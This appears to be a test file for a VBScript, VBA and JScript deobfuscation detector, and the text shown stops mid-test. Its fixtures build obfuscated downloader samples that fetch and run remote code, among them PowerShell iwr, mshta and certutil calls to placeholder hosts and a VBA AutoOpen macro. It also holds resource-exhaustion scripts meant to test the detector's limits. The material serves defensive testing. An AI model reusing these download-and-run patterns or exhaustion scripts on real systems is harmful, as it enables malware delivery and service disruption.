'use strict';
// script-eval.test.js — the VBScript / VBA and JScript evaluators
// (src/decoders/vbs-obfuscation.js, jscript-obfuscation.js,
// script-eval.js): what they resolve, what they leave alone, when they
// make a finding, and that hostile scripts stay within their bounds.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { scriptEncode } = require('../deobf-depth/transforms.js');

const L = D.loadLoupe({});
const Det = L.EncodedContentDetector;

function vbs(text, tag) {
  const d = new Det();
  const c = d._findVbsObfuscationCandidates(text, { formatTag: tag || 'vbs' });
  return { d, c, top: c[0] };
}
function js(text, tag) {
  const d = new Det();
  const c = d._findJScriptObfuscationCandidates(text, { formatTag: tag || 'js' });
  return { d, c, top: c[0] };
}
async function scan(text, formatTag) {
  const d = new Det();
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
const evalFindings = (list) => (list || []).filter(f => f && /^(?:VBScript|JScript) deobfuscation$/.test(f.encoding));
const layerTexts = (list) => {
  const out = [];
  const walk = (fs) => { for (const f of fs || []) { if (f._deobfuscatedText) out.push(f._deobfuscatedText); walk(f.innerFindings); } };
  walk(list);
  return out;
};

// ── VBScript: what resolves ────────────────────────────────────────────────

test('VBScript: Chr with arithmetic, ChrW(&H..), StrReverse, Replace, Mid, Split / Join fold to literals', () => {
  const src = [
    'a = Chr(104) & Chr(116 + 0) & ChrW(&H74) & Chr(224 / 2) & Chr(115 Xor 0)',
    'b = StrReverse("dilavni.elpmaxe.ld")',
    'c = Replace("/s~t~age.p~s1", "~", "")',
    'd = Mid("xxWScript.Shellyy", 3, 13) & Left("!", 0) & Right("abc", 0)',
    'e = Join(Split("po|wer|shell", "|"), "")',
    'Set o = CreateObject(d)',
    'o.Run e & " -c iwr " & a & "://" & b & c, 0',
  ].join('\n');
  const { top } = vbs(src);
  assert.ok(top, 'a candidate');
  const t = top.deobfuscated;
  assert.match(t, /^a = "https"$/m);
  assert.match(t, /^b = "dl\.example\.invalid"$/m);
  assert.match(t, /^c = "\/stage\.ps1"$/m);
  assert.match(t, /^d = "WScript\.Shell"$/m);
  assert.match(t, /^e = "powershell"$/m);
  assert.match(t, /o\.Run "powershell -c iwr https:\/\/dl\.example\.invalid\/stage\.ps1", 0/);
});

test('VBScript: a decoder function with an XOR key, called from another module (VBA)', () => {
  const key = 23;
  const hex = Array.from('https://m.example.invalid/x.ps1').map(c => ((c.charCodeAt(0) ^ key) & 255).toString(16).padStart(2, '0').toUpperCase()).join('');
  const src = [
    'Attribute VB_Name = "Module1"',
    'Sub AutoOpen()',
    '    Dim u',
    '    u = Dk("' + hex + '")',
    '    Shell "powershell -c iwr " & u, vbHide',
    'End Sub',
    'Attribute VB_Name = "Module2"',
    'Public Function Dk(ByVal s As String) As String',
    '    Dim i As Long',
    '    For i = 1 To Len(s) Step 2',
    '        Dk = Dk & Chr$(Val("&H" & Mid$(s, i, 2)) Xor ' + key + ')',
    '    Next i',
    'End Function',
  ].join('\n');
  const { top } = vbs(src, 'vba');
  assert.match(top.deobfuscated, /u = "https:\/\/m\.example\.invalid\/x\.ps1"/);
  // The decoder function keeps its text: its lines ran with many values.
  assert.match(top.deobfuscated, /Dk = Dk & Chr\$\(Val\("&H" & Mid\$\(s, i, 2\)\) Xor 23\)/);
});

test('VBScript: Execute onion, three layers, each a layer of the finding', async () => {
  const payload = 'CreateObject("WScript.Shell").Run "mshta http://198.51.100.5/x.hta", 0';
  const l2 = 'Execute StrReverse("' + payload.split('').reverse().join('').replace(/"/g, '""') + '")';
  const l1 = 'ExecuteGlobal ' + Array.from(l2).map(c => 'Chr(' + c.charCodeAt(0) + ')').join(' & ');
  const src = 'Dim a\na = Array(' + Array.from(l1).map(c => c.charCodeAt(0) + 3).join(', ') + ')\nFor Each c In a\n    s = s & Chr(c - 3)\nNext\nExecute s\n';
  const f = evalFindings(await scan(src, 'vbs'));
  assert.equal(f.length, 1);
  assert.ok(['high', 'critical'].includes(f[0].severity));
  const texts = layerTexts(f);
  assert.ok(texts.some(t => t.trim() === payload), 'the innermost layer is the payload');
  // The top text has every layer in place.
  assert.ok(f[0]._deobfuscatedText.includes(payload));
  assert.equal(f[0].innerFindings[0].innerFindings[0].innerFindings[0]._deobfuscatedText.trim(), payload);
  assert.ok(f[0].iocs.some(i => i.url === 'http://198.51.100.5/x.hta'));
});

test('VBScript: MSXML bin.base64 and ADODB.Stream turn Base64 into text', () => {
  const b64 = Buffer.from('powershell -nop -c iwr https://b.example.invalid/p').toString('base64');
  const src = [
    'Function D(s)',
    '    Set x = CreateObject("Msxml2.DOMDocument.6.0").createElement("b")',
    '    x.DataType = "bin.base64"',
    '    x.Text = s',
    '    Set st = CreateObject("ADODB.Stream")',
    '    st.Type = 1',
    '    st.Open',
    '    st.Write x.nodeTypedValue',
    '    st.Position = 0',
    '    st.Type = 2',
    '    st.Charset = "us-ascii"',
    '    D = st.ReadText',
    'End Function',
    'CreateObject("WScript.Shell").Run D("' + b64 + '"), 0',
  ].join('\n');
  const { top } = vbs(src);
  assert.match(top.deobfuscated, /\.Run "powershell -nop -c iwr https:\/\/b\.example\.invalid\/p", 0/);
});

test('VBScript: what cannot be known stays as the script wrote it', () => {
  const src = 'p = Environ("TEMP") & StrReverse("exe.a\\")\nSet s = CreateObject(StrReverse("llehS.tpircSW"))\ns.Run p, 0';
  const { top } = vbs(src);
  assert.match(top.deobfuscated, /^p = Environ\("TEMP"\) & "\\a\.exe"$/m);
  assert.match(top.deobfuscated, /CreateObject\("WScript\.Shell"\)/);
  assert.ok(!/⟨/.test(top.deobfuscated));
});

test('VBScript: script blocks of an HTA share one scope', () => {
  const html = '<html><head><HTA:APPLICATION ID="x"/>\n<script language="VBScript">\nk = StrReverse("exe.dmc")\n</script>\n<script language="vbscript">\nCreateObject("WScript.Shell").Run k & " /c whoami", 0\n</script></head></html>';
  const { c } = vbs(html, 'hta');
  assert.equal(c.length, 2);
  assert.match(c[1].deobfuscated, /Run "cmd\.exe \/c whoami", 0/);
  assert.equal(html.slice(c[1].offset, c[1].offset + c[1].length), c[1].raw);
});

// ── VBScript: what is not reported ─────────────────────────────────────────

test('VBScript: ordinary string building is not a finding', async () => {
  const benign = [
    'Option Explicit',
    'Const HOST = "intranet.example.com"',
    'Dim msg, url, q',
    'q = Chr(34)',
    'url = "https://" & HOST & "/api/upload"',
    'msg = "Copied " & q & WScript.Arguments(0) & q & vbCrLf & "Done."',
    'MsgBox msg & vbTab & Replace(url, "/", "\\")',
    'Set sh = CreateObject("WScript.Shell")',
    'sh.Run "cmd.exe /c copy " & q & WScript.Arguments(0) & q & " C:\\Backup\\", 0, True',
  ].join('\n');
  assert.equal(evalFindings(await scan(benign, 'vbs')).length, 0);
  // Event handlers generated with ExecuteGlobal (game and installer
  // scripts do this): the code says nothing the source does not.
  const generated = 'For i = 1 To 3\n    ExecuteGlobal "Sub Kicker" & i & "_Hit : PlaySound ""fx_kicker"" : End Sub"\nNext\n';
  assert.equal(evalFindings(await scan(generated, 'vbs')).length, 0);
});

// ── JScript ────────────────────────────────────────────────────────────────

test('JScript: fromCharCode with a key, split/reverse/join, replace, escapes and an eval layer', async () => {
  const cmd = 'powershell -nop -c iwr https://j.example.invalid/p.ps1';
  const layer = 'new ActiveXObject(["WScr", "ipt.", "Shell"].join("")).Run(d([' + Array.from(cmd).map(c => c.charCodeAt(0) + 9).join(',') + ']), 0);';
  const src = 'function d(a) { var s = ""; for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i] - 9); return s; }\n'
    + 'var u = "\\x68\\x74\\x74\\x70";\n'
    + 'var l = ' + JSON.stringify(layer.split('').reverse().join('')) + ';\n'
    + 'eval(l.split("").reverse().join(""));\n'
    + 'var t = "ht~tp~s:".replace(/~/g, "");\n';
  const f = evalFindings(await scan(src, 'js'));
  assert.equal(f.length, 1);
  const top = f[0]._deobfuscatedText;
  assert.match(top, /var u = 'http';/);
  assert.match(top, /var t = 'https:';/);
  assert.match(top, /new ActiveXObject\('WScript\.Shell'\)\.Run\('powershell -nop -c iwr https:\/\/j\.example\.invalid\/p\.ps1', 0\)/);
  assert.ok(f[0].iocs.some(i => i.url === 'https://j.example.invalid/p.ps1'));
  assert.equal(f[0].innerFindings[0].encoding, 'JScript eval');
});

test('JScript: Function(...)() and a string table read through a rotated decoder', () => {
  const src = "var _0x1a = ['https://r.example.invalid/c', 'href', 'location'];\n"
    + "(function (a, n) { while (--n) a.push(a.shift()); }(_0x1a, 4));\n"
    + "function _0x2b(i) { return _0x1a[i]; }\n"
    + "window[_0x2b(2)][_0x2b(1)] = _0x2b(0);\n"
    + "new Function(String.fromCharCode(97,108,101,114,116,40,49,41))();\n";
  const { top } = js(src);
  // `while (--n)` from 4 turns the three entries three times: back where
  // they were.
  assert.match(top.deobfuscated, /window\.location\.href = 'https:\/\/r\.example\.invalid\/c';/);
  assert.equal(top.layers[0].kind, 'Function');
  assert.equal(top.layers[0].code, 'alert(1)');
});

test('JScript: ordinary code is not a finding', async () => {
  const benign = 'var parts = ["a", "b"]; var s = parts.join("-");\n'
    + 'function pad(n) { return ("00" + n).slice(-2); }\n'
    + 'document.title = "Report " + pad(3) + " of " + pad(12);\n'
    + 'var hasXhr = typeof window.ActiveXObject !== "undefined";\n';
  assert.equal(evalFindings(await scan(benign, 'js')).length, 0);
});

// ── Script Encoder (.vbe / .jse) ───────────────────────────────────────────

test('Script Encoder: a .vbe decodes, and its VBScript is evaluated', async () => {
  const plain = 'Set o = CreateObject(StrReverse("llehS.tpircSW"))\r\no.Run "certutil -urlcache -f http://e.example.invalid/a a.exe <x> @", 0';
  const enc = scriptEncode(plain);
  const d = new Det();
  const c = d._findScriptEncodedCandidates('<script language="VBScript.Encode">' + enc + '</script>', {});
  assert.equal(c.length, 1);
  assert.equal(new TextDecoder().decode(d._decodeScriptEncoded(c[0].raw)), plain);
  const list = await scan(enc, 'plaintext');
  const texts = layerTexts(list);
  assert.ok(texts.some(t => t.includes('CreateObject("WScript.Shell")')), 'the decoded script is deobfuscated');
});

// ── Hostile scripts ────────────────────────────────────────────────────────
// Each stays inside the per-file budget (PARSER_LIMITS.SCRIPT_EVAL_*): it
// finishes, quickly, without a huge string or a deep stack.

const LIMIT_MS = 4000; // the evaluation budget (2 s) and the rewrite's (0.5 s), with room for a slow box

function timed(fn) {
  const t0 = Date.now();
  const r = fn();
  return { r, ms: Date.now() - t0 };
}

const HOSTILE_VBS = {
  'String() of a hundred million': 'x = String(100000000, "A")\nExecute x',
  'a loop that doubles a string': 's = "AB"\nFor i = 1 To 200\n    s = s & s\nNext\nExecute s',
  'Space() and Replace() amplification': 's = Space(1000000)\nFor i = 1 To 50\n    s = Replace(s, " ", "  ")\nNext',
  'an endless Do loop': 'Do\n    n = Chr(65)\nLoop',
  'a script that Executes itself': 'c = "Execute c"\nExecute c',
  'unbounded recursion': 'Function F(x)\n    F = F(x & "a")\nEnd Function\ny = F("")',
  'ten thousand nested parentheses': 'x = ' + '('.repeat(10000) + '1' + ')'.repeat(10000),
  'a hundred thousand Chr() in one expression': 'x = ' + Array(100000).fill('Chr(65)').join(' & '),
  'a megabyte of one keyword': 'Execute '.repeat(130000),
  'a deep member chain': 'x = a' + '.b'.repeat(50000),
};

for (const [name, src] of Object.entries(HOSTILE_VBS)) {
  test('hostile VBScript: ' + name, () => {
    const { r, ms } = timed(() => vbs(src));
    assert.ok(ms < LIMIT_MS, name + ' took ' + ms + ' ms');
    for (const c of r.c) assert.ok(c.deobfuscated.length <= Math.max(2 * 1024 * 1024, 4 * src.length), 'output bounded');
  });
}

const HOSTILE_JS = {
  'an endless loop': 'while (true) { n = String.fromCharCode(65); }',
  'a loop that doubles a string': 'var s = "ab"; for (var i = 0; i < 200; i++) s += s; eval(s);',
  'repeat() of a billion': 'var s = "a".repeat(1e9); eval(s);',
  'an array of a billion': 'var a = new Array(1e9); a[1e9 - 1] = 1; a.join(",");',
  'catastrophic regular expression': 'var s = "' + 'a'.repeat(40) + '!"; s.replace(/(a+)+$/, ""); s.split(/(a|a)*b/);',
  'unbounded recursion': 'function f(x) { return f(x + "a"); } f("");',
  'an eval that evals itself': 'var c = "eval(c)"; eval(c);',
  'ten thousand nested parentheses': 'var x = ' + '('.repeat(10000) + '1' + ')'.repeat(10000) + ';',
  'a hundred thousand concatenations': 'var x = ' + Array(100000).fill('"a"').join(' + ') + ';',
  'a megabyte of one keyword': 'eval('.repeat(170000),
  'a deep member chain': 'var x = a' + '.b'.repeat(50000) + ';',
  'fromCharCode of a million arguments': 'var s = String.fromCharCode(' + Array(200000).fill('65').join(',') + '); eval(s);',
};

for (const [name, src] of Object.entries(HOSTILE_JS)) {
  test('hostile JScript: ' + name, () => {
    const { r, ms } = timed(() => js(src));
    assert.ok(ms < LIMIT_MS, name + ' took ' + ms + ' ms');
    for (const c of r.c) assert.ok(c.deobfuscated.length <= Math.max(2 * 1024 * 1024, 4 * src.length), 'output bounded');
  });
}

// ── Hostile scripts: time, memory, the host's stack ──────────────────────
// Each runs through the finder with a budget of its own: the real one for
// what stops on memory or steps, a short clock (`ms`) for what runs until
// time is up, so a pass shows the clock is read in time (the evaluation
// ends within the budget's time and one operation). What is counted as
// held never passes the memory budget.

const SE = L.ScriptEval;
const nest = (n, inner) => '('.repeat(n) + inner + ')'.repeat(n);

function bounded(lang, src, opts) {
  const d = new Det();
  const b = SE.makeBudget(opts || {});
  d._ownScriptEvalBudget = b;
  const t0 = Date.now();
  const c = lang === 'js'
    ? d._findJScriptObfuscationCandidates(src, { formatTag: 'js' })
    : d._findVbsObfuscationCandidates(src, { formatTag: 'vbs' });
  return { c, b, ms: Date.now() - t0 };
}

// [name, language, script, what stops it (a pattern for `stopped`, or
// null when it finishes), budget overrides]
const SHORT = { ms: 400 };
const HOSTILE = [
  ['an array of a million slices', 'js', 'var a=[]; for (var i=0;i<1000000;i++) a.push(i); var b=[]; eval("1"); for (var j=0;j<100000;j++) b.push(a.slice());', /memory|step|time/, SHORT],
  ['fresh megabyte strings kept', 'js', 'var s="a".repeat(1000000); var b=[]; eval("1"); for (var j=0;j<100000;j++) b.push(s.toUpperCase().toLowerCase());', /memory/],
  ['a megabyte split into kept arrays', 'js', 'var s="a".repeat(1000000); var b=[]; eval("1"); for (var j=0;j<100000;j++) b.push(s.split(""));', /memory/],
  ['arrays doubled by concat', 'js', 'var a=[1,2,3,4,5,6,7,8]; eval("1"); var b=[]; while(true){ a=a.concat(a); b.push(a.concat([1])); }', /memory|step|time/, SHORT],
  ['map making arrays', 'js', 'var a=[]; for (var i=0;i<100000;i++) a.push(i); eval("1"); var b=[]; for (var j=0;j<1000;j++) b.push(a.map(function(x){return [x,x,x,x]}));', /memory|step|time/, SHORT],
  ['replace of a megabyte kept', 'js', 'var s="ab".repeat(500000); var b=[]; eval("1"); for (var j=0;j<100000;j++) b.push(s.replace(/a/g, "c"+j));', /memory|step|time/, SHORT],
  ['an array indexOf in a loop', 'js', 'var a=[]; for (var i=0;i<500000;i++) a.push(i); eval("1"); for (var j=0;j<10000000;j++) a.indexOf(-1);', /memory|step|time/, SHORT],
  ['/a+b/ on 16 KiB in a loop', 'js', 'var s = "a".repeat(16000); var r = /a+b/; eval("1"); for (var i = 0; i < 1000000; i++) { r.test(s); }', /step|time/, SHORT],
  ['/a{0,300}a{0,300}a{0,300}b/ on 200 KB', 'js', 'var s = "a".repeat(200000); var r = /a{0,300}a{0,300}a{0,300}b/; eval("1"); r.test(s);', null],
  ['sixty a{9999} on 250 KB', 'js', 'var s = "a".repeat(250000); var r = /' + 'a{9999}'.repeat(60) + 'b/; eval("1"); for (var i=0;i<1000;i++) r.test(s);', null],
  ['thirty alternation groups', 'js', 'var s = "a".repeat(40) + "!"; eval("1"); /^' + '(a|aa|aaa|aaaa)'.repeat(30) + '$/.test(s);', null],
  ['/a+b/ at its limit in a loop', 'js', 'var s = "a".repeat(7300); var r = /a+b/; eval("1"); for (;;) r.test(s);', /time/, SHORT],
  ['/\\S{900}!/ at its limit in a loop', 'js', 'var s = "q".repeat(44000); var r = /\\S{900}!/; eval("1"); for (;;) r.test(s);', /time/, SHORT],
  ['eval of a growing program a million times', 'js', 'var c = "1+1"; for (var i=0;i<1000000;i++) eval(c + ";" + i);', /memory|step|time/, SHORT],
  ['trimEnd of a long run of spaces', 'js', 'var s = " ".repeat(1000000) + "x"; eval("1"); for (;;) s.trimEnd();', /step|time/, SHORT],
  ['lastIndexOf at its worst', 'js', 'var s = "a".repeat(1000000); var p = "a".repeat(500000) + "b"; eval("1"); for (;;) s.lastIndexOf(p);', /step|time/, SHORT],
  ['copies of a string built by +, kept and read', 'js', 'var t = "a".repeat(1000000); var b = []; eval("1"); for (var j = 0; j < 100000; j++) { t = t + "y"; b.push(t); b[j].indexOf("z"); }', /memory/],
  ['copies in variables eval makes', 'js', 'var t = "a".repeat(1000000); eval("1"); for (var j = 0; j < 100000; j++) { t = t + "y"; eval("v" + j + " = t; v" + j + ".indexOf(\'z\')"); }', /memory/],
  ['copies held up the stack', 'js', 'var t = "a".repeat(1000000); function f(n){ t = t + "y"; t.indexOf("z"); var u = t; return n > 0 ? u + f(n-1).charAt(0) : u; } eval("1"); for (;;) f(60);', /memory|step|time/, SHORT],
  ['short pieces of long strings', 'js', 'var t = "a".repeat(1000000); var b = []; eval("1"); for (var j = 0; j < 100000; j++) { t = t + "y"; b.push(t.substr(5, 20)); }', /memory|step|time/, SHORT],
  ['closures keeping their scopes', 'js', 'var t = "a".repeat(1000000); function mk(){ var big = t + "x"; big.indexOf("z"); return function(){ return big; }; } var fs = []; eval("1"); for (var i = 0; i < 100000; i++) { t = t + "y"; fs.push(mk()); }', /memory/],
  ['methods keeping their strings', 'js', 'var s = "a".repeat(1000000); var fs = []; eval("1"); for (var i = 0; i < 100000; i++) { s = s + "y"; s.indexOf("z"); fs.push(s.charAt); }', /memory/],
  ['a megabyte of statements', 'js', 'x=1;'.repeat(249000) + 'eval("1");', /memory|time/],
  ['a million Function()s', 'js', 'var fs = []; eval("1"); for (var i = 0; i < 1000000; i++) fs.push(new Function("return " + i));', /memory|step|time/, SHORT],
  ['a "$\'" replacement per match', 'js', 'var s = "a".repeat(10000); eval("1"); var r = s.replace(/a/g, "$\'$\'");', null],
  ['an array inside itself as text', 'js', 'var a = [1]; a.push(a); eval("1"); for (;;) { var s = a + ""; }', /step|time/, SHORT],
  ['arrays nested 100 000 deep as text', 'js', 'var a = []; for (var i = 0; i < 100000; i++) a = [a]; eval("1"); var s = "" + a;', /memory|step|time|^$/, SHORT],
  ['a 300 000-item spread', 'js', 'var a = []; for (var i = 0; i < 300000; i++) a.push(i); eval("1"); var m = Math.max.apply(null, a); var b = [].concat(a); function f(){ return arguments.length; } var n = f(...a); var c = [...a, ...a]; String.fromCodePoint(...a);', /memory|step|time|^$/, SHORT],
  ['new Array(1e6) in a loop', 'js', 'var b = []; eval("1"); for (;;) b.push(new Array(1000000));', /memory/],
  ['a bind chain 100 000 long', 'js', 'var g = function(x){ return x; }; for (var i = 0; i < 100000; i++) g = g.bind(null); eval("1"); var r = g("a");', /memory|step|time|^$/, SHORT],
  ['recursion times nesting', 'js', 'function f(n){ return n > 0 ? [1].map(function(){ return ' + nest(90, 'f(n-1)') + '; }).join("") + "a" : "b"; } eval("1"); var r = f(31);', null],
  ['megabyte property names', 'js', 'var o = {}; var k = "x".repeat(1000000); eval("1"); for (var i=0;i<100000;i++) o[k + i] = 1;', /memory/],
  ['megabyte property names on a function and a host object', 'js', 'var k = "x".repeat(1000000); eval("1"); function f(){} for (var i=0;i<100000;i++) { f[k + i] = 1; WScript[k + i] = 2; }', /memory/],
  ['megabyte keys in an object literal', 'js', 'var k = "x".repeat(1000000); eval("1"); var b=[]; for (var i=0;i<100000;i++) { b.push({[k + i]: 1}); }', /memory/],
  ['/\\s+$/ on a long run of spaces', 'js', 'var s = " ".repeat(100000) + "x"; eval("1"); for (var i=0;i<1000;i++) { /\\s+$/.test(s); s.replace(/\\s+$/, ""); /a+\\b!/.test(s); }', null],
  ['an array with one item at four billion', 'js', 'var a = []; a[4000000000] = 1; var c = [1]; c.length = 1000000000; eval("1"); a.join(""); a.reverse(); a.slice(); c.join("x"); c.reverse(); c.concat(c);', null],
  ['an array of fresh strings (VBScript)', 'vbs', 'Dim b(100000)\ns = String(1000000, "a")\nFor j = 0 To 100000\n b(j) = UCase(s) & j\nNext\nExecute "x=1"', /memory/],
  ['Split of a megabyte, kept', 'vbs', 's = String(1000000, "a")\nDim b(100000)\nFor j = 0 To 100000\n b(j) = Split(s, "a")\nNext\nExecute "x=1"', /memory|step|time/, SHORT],
  ['Join into kept strings', 'vbs', 'a = Split(String(100000, "a"), "a")\nDim b(100000)\nFor j = 0 To 100000\n b(j) = Join(a, "xxxxxxxxxx")\nNext\nExecute "x=1"', /memory/],
  ['long strings compared in a loop', 'vbs', 's = String(1000000, "a")\nt = String(1000000, "a")\nDo\n If s = t Then n = n + 1\n If StrComp(s, t, 1) = 0 Then n = n + 1\n u = LCase(s)\nLoop\nExecute "x=1"', /step|time/, SHORT],
  ['RTrim and Trim of a long run', 'vbs', 's = Space(1000000) & "x"\nDo\n t = RTrim(s)\n t = Trim(s)\nLoop\nExecute "x=1"', /memory|step|time/, SHORT],
  ['a long number-like string compared', 'vbs', 's = String(1000000, "1") & "x"\nDo\n If s = 5 Then x = 1\n If s Then x = 2\nLoop\nExecute "x=1"', /step|time/, SHORT],
  ['InStrRev at its worst', 'vbs', 's = String(1000000, "a")\np = String(500000, "a") & "b"\nDo\n n = InStrRev(s, p)\nLoop\nExecute "x=1"', /step|time/, SHORT],
  ['copies of a string built by &, kept and read', 'vbs', 't = String(1000000, "a")\nDim b(100000)\nFor j = 0 To 100000\n t = t & "y"\n b(j) = t\n n = InStr(b(j), "z")\nNext\nExecute "x=1"', /memory/],
  ['short pieces of long strings (VBScript)', 'vbs', 't = String(1000000, "a")\nDim b(100000)\nFor j = 0 To 100000\n t = t & "y"\n b(j) = Mid(t, 5, 20)\nNext\nExecute "x=1"', /memory|step|time/, SHORT],
  ['WriteText a megabyte at a time', 'vbs', 'Set st = CreateObject("ADODB.Stream")\ns = String(1000000, "a")\nFor j = 0 To 100000\n st.WriteText s\nNext\nExecute "x=1"', null],
  ['copies held up the stack (VBScript)', 'vbs', 'Function F(n)\n t = t & "y"\n m = InStr(t, "z")\n If n > 0 Then F = t & F(n-1) Else F = t\nEnd Function\nt = String(1000000, "a")\nDo\n x = F(45)\nLoop\nExecute "x=1"', /memory|step|time/, SHORT],
  ['Execute of a large new program in a loop', 'vbs', 'c = String(500000, ":")\nFor i = 1 To 1000\n Execute c & "x" & i & "=1"\nNext', /memory/],
  ['nested Ifs in recursion', 'vbs', 'Function F(n)\n' + 'If n >= 0 Then\n'.repeat(60) + 'If n > 0 Then F = F(n-1) & "a" Else F = "b"\n' + 'End If\n'.repeat(60) + 'End Function\nr = F(47)\nExecute r', null],
  ['a megabyte of statements (VBScript)', 'vbs', 'x=1:'.repeat(249000) + 'Execute "x=1"', /memory|step|time/],
  ['ReDim of a million, kept', 'vbs', 'For j = 0 To 100000\n ReDim a(999999)\n b = a\nNext\nExecute "x=1"', /memory/],
  ['an unknown branch growing a string', 'vbs', 't = String(1000000, "a")\nFor i = 0 To 1000000\n If Rnd > 0.5 Then t = t & "y" : n = InStr(t, "z")\nNext\nExecute "x=1"', /memory|step|time/, SHORT],
];

for (const [name, lang, src, stops, opts] of HOSTILE) {
  test('hostile, bounded: ' + name, () => {
    const { c, b, ms } = bounded(lang, src, opts);
    // The clock is read at least every 1 024 steps and after anything
    // long (a regular expression's worst is about 0.15 s), and the
    // rewrite has 0.4 s of its own: generous room for a slow CI box.
    assert.ok(ms < b.ms + 3000, name + ' took ' + ms + ' ms on a ' + b.ms + ' ms budget');
    assert.ok(b.mem <= b.maxMem, name + ' held ' + b.mem + ' bytes');
    // A loop that would run for ever is cut short (`loop` in
    // jscript-obfuscation.js), or the budget stops it.
    // A script too dense to read leaves its reason on the budget
    // (`unread`).
    const stopped = (c[0] && (c[0].stopped || (c[0].counts && c[0].counts.loopsCut ? 'a loop cut short on steps' : ''))) || b.spent || b.unread || '';
    if (stops) assert.match(stopped, stops, name + ': ' + stopped);
    for (const x of c) assert.ok(x.deobfuscated.length <= 2 * 1024 * 1024 + 4 * src.length, 'output bounded');
  });
}

test('hostile, whole scan: the reviewed cases finish inside the budget', async () => {
  const cases = [
    ['js', 'var a = [' + '"x",'.repeat(300000) + '"y"]; eval("1"); for (var i=0;i<100;i++) a = a.concat(a);'],
    ['js', 'var s = "a".repeat(200000); var r = /a{0,300}a{0,300}a{0,300}b/; eval("1"); r.test(s);'],
    ['js', 'var s="a".repeat(1000000); var b=[]; eval("1"); for (var j=0;j<100000;j++) b.push(s.split(""));'],
    ['vbs', 'Dim b(100000)\ns = String(1000000, "a")\nFor j = 0 To 100000\n b(j) = UCase(s) & j\nNext\nExecute "x=1"'],
  ];
  for (const [tag, src] of cases) {
    const t0 = Date.now();
    await scan(src, tag);
    assert.ok(Date.now() - t0 < 6000, tag + ' scan took ' + (Date.now() - t0) + ' ms');
  }
});

test('the clock is read whenever the step count crosses a multiple of 1 024', () => {
  const b = SE.makeBudget({ ms: 1 });
  const until = Date.now() + 5;
  while (Date.now() < until) { /* let the deadline pass */ }
  b.tick(1);                                 // 1: no crossing yet
  assert.throws(() => b.tick(5000), (e) => e instanceof SE.BudgetError && /time/.test(e.reason));
  assert.equal(b.kind, 'time');
});

test('the memory budget stops, and the visit pass cap is not mistaken for it', () => {
  const b = SE.makeBudget({ maxMem: 1000 });
  b.hold(900);
  assert.throws(() => b.hold(200), (e) => e instanceof SE.BudgetError && /memory/.test(e.reason));
  const c = SE.makeBudget({ maxMem: 1000 });
  assert.throws(() => c.capped(10, () => { c.hold(5000); }), (e) => /memory/.test(e.reason));
  const d = SE.makeBudget();
  d.capped(10, () => { for (;;) d.tick(1); });
  assert.equal(d.spent, null, 'running out of the visit pass\'s steps is not running out');
});

test('regular expressions: what is refused, and the cost of what runs', () => {
  const shape = (s, f) => L.JsEval.regexShape(s, f || '');
  for (const p of ['(a+)+$', '(a|a)*b', '(a)\\1', '(?=a)b', '(?<=a)b', '(?<n>a)', 'a+b+', 'a*.*', '\\p{L}+', 'a{2,1}']) {
    assert.equal(shape(p, p.includes('\\p') ? 'u' : ''), null, p + ' is refused');
  }
  const cost = (s, n, f) => L.JsEval.regexCost(shape(s, f), n);
  const MAX = SE.makeBudget().maxRegexCost;
  // What deobfuscation needs runs on a megabyte.
  assert.ok(cost('\\b\\w+\\b', 1 << 20, 'g') <= MAX, 'the packer\'s word pattern');
  assert.ok(cost('[^A-Za-z0-9+/=]', 1 << 20, 'g') <= MAX);
  assert.ok(cost('\\bk3\\b', 1 << 20, 'g') <= MAX, 'the old packer\'s per-word pattern');
  assert.ok(cost('=+', 1 << 20) <= MAX);
  assert.ok(cost('^a{0,3000}b', 1 << 20) <= MAX, 'anchored');
  // The reviewed shapes, at their sizes, do not.
  assert.ok(cost('a{0,300}a{0,300}a{0,300}b', 200000) > MAX);
  assert.ok(cost('a{9999}'.repeat(60) + 'b', 250000) > MAX);
  assert.ok(cost('^' + '(a|aa|aaa|aaaa)'.repeat(30) + '$', 41) > MAX);
  assert.ok(cost('a+b', 16000) > MAX);
  assert.ok(cost('a?'.repeat(30) + 'a'.repeat(30), 30) > MAX);
});

test('regular expressions: a call at the cost limit takes a fraction of a second', () => {
  const MAX = SE.makeBudget().maxRegexCost;
  for (const [src, flags, unit] of [['a+b', '', 'a'], ['\\S{900}!', '', 'q'], ['[^x]+x', 'iu', '\u017f'], ['a?a?a?a?a?a?a?a?a?a?a?a?aaaaaaaaaaaab', '', 'a']]) {
    const sh = L.JsEval.regexShape(src, flags);
    let lo = 0, hi = 1 << 20;
    while (lo < hi) { const mid = Math.ceil((lo + hi) / 2); if (L.JsEval.regexCost(sh, mid) <= MAX) lo = mid; else hi = mid - 1; }
    const s = unit.repeat(lo);
    const t0 = Date.now();
    new RegExp(src, flags).test(s);
    assert.ok(Date.now() - t0 < 1500, src + ' on ' + lo + ' took ' + (Date.now() - t0) + ' ms');
  }
});

test('a piece of a long string is a copy; the helpers agree with the engine', () => {
  const big = 'x'.repeat(100000) + 'abcdefghijklmnopqrstuvwxyz';
  assert.equal(SE.own(big.slice(100000, 100020), big.length), big.slice(100000, 100020));
  for (const [s, p, f] of [['abcabcabc', 'abc', undefined], ['abcabcabc', 'abc', 4], ['a'.repeat(5000), 'a'.repeat(20), 100], ['a'.repeat(5000) + 'b', 'a'.repeat(20) + 'b', undefined], ['xyz', '', 1], ['x'.repeat(5000), 'y'.repeat(30), undefined]]) {
    assert.equal(SE.lastIndex(s, p, f), s.lastIndexOf(p, f), JSON.stringify([s.length, p.length, f]));
  }
  assert.equal(SE.isStackError(new RangeError('x')), true);
  assert.equal(SE.isStackError({ name: 'InternalError' }), true);
  assert.equal(SE.isStackError(new Error('x')), false);
});

test('JScript built-ins rewritten for bounds keep their results', () => {
  const run = (src) => L.JsEval.run([src], SE.makeBudget())[0].text;
  const t = run([
    'var a = "  x  ".trimEnd(), b = "  x  ".trimStart(), c = "" + "' + 'ab'.repeat(3000) + 'c".lastIndexOf("' + 'ab'.repeat(20) + '");',
    'var d = "a-b-c".replace(/-/g, "[$&$$]"), e = "abc".replace(/b/, "$\'$`"), f = "a1b2".replace(/(\\d)/g, "<$1>");',
    'var g = "a,b,c,d".split(",", 2).join("+"), h = Math.max(3, 9, 4) + "", i = String.fromCodePoint(72, 105);',
    'var q = [3, 4]; q.unshift(1, 2); var j = q.join(""); var r = [1, 2, 3, 4]; r.splice(1, 2, "x", "y", "z"); var k = r.join("");',
